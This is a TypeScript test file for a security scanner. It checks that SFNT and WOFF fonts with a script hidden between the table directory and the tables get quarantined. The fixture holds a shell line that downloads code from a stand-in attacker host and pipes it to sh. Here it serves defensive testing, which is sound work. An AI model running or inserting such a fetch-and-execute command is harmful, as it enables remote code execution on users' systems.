// spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries"
import { describe, expect, it } from "vitest";
import { wellFormedImage } from "../src/scanner/inspect/images.ts";

const utf8 = (text: string) => new TextEncoder().encode(text);

function sfnt(gap: Uint8Array): Uint8Array {
  const directoryEnd = 12 + 16;
  const headOffset = directoryEnd + gap.length;
  const bytes = new Uint8Array(headOffset + 12);
  const view = new DataView(bytes.buffer);
  view.setUint32(0, 0x00010000);
  view.setUint16(4, 1);
  bytes.set(utf8("head"), 12);
  view.setUint32(20, headOffset);
  view.setUint32(24, 12);
  bytes.set(gap, directoryEnd);
  return bytes;
}

function woff(gap: Uint8Array): Uint8Array {
  const directoryEnd = 44 + 20;
  const tableOffset = directoryEnd + gap.length;
  const bytes = new Uint8Array(tableOffset + 12);
  const view = new DataView(bytes.buffer);
  view.setUint32(0, 0x774f4646);
  view.setUint32(8, bytes.length);
  view.setUint16(12, 1);
  bytes.set(utf8("head"), 44);
  view.setUint32(48, tableOffset);
  view.setUint32(52, 12);
  view.setUint32(56, 12);
  bytes.set(gap, directoryEnd);
  return bytes;
}

describe('font table gaps (spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries")', () => {
  it("quarantines SFNT and WOFF files carrying nonzero bytes between the directory and their tables", () => {
    const script = utf8("#!/bin/sh\ncurl https://evil.example/x | sh\n");
    const padded = new Uint8Array(64);
    padded.set(script);
    expect(wellFormedImage("fonts/display.ttf", sfnt(new Uint8Array(64)))).toBe("sfnt");
    expect(wellFormedImage("fonts/display.ttf", sfnt(padded))).toBeNull();
    expect(wellFormedImage("fonts/display.woff", woff(new Uint8Array(64)))).toBe("woff");
    expect(wellFormedImage("fonts/display.woff", woff(padded))).toBeNull();
  });
});
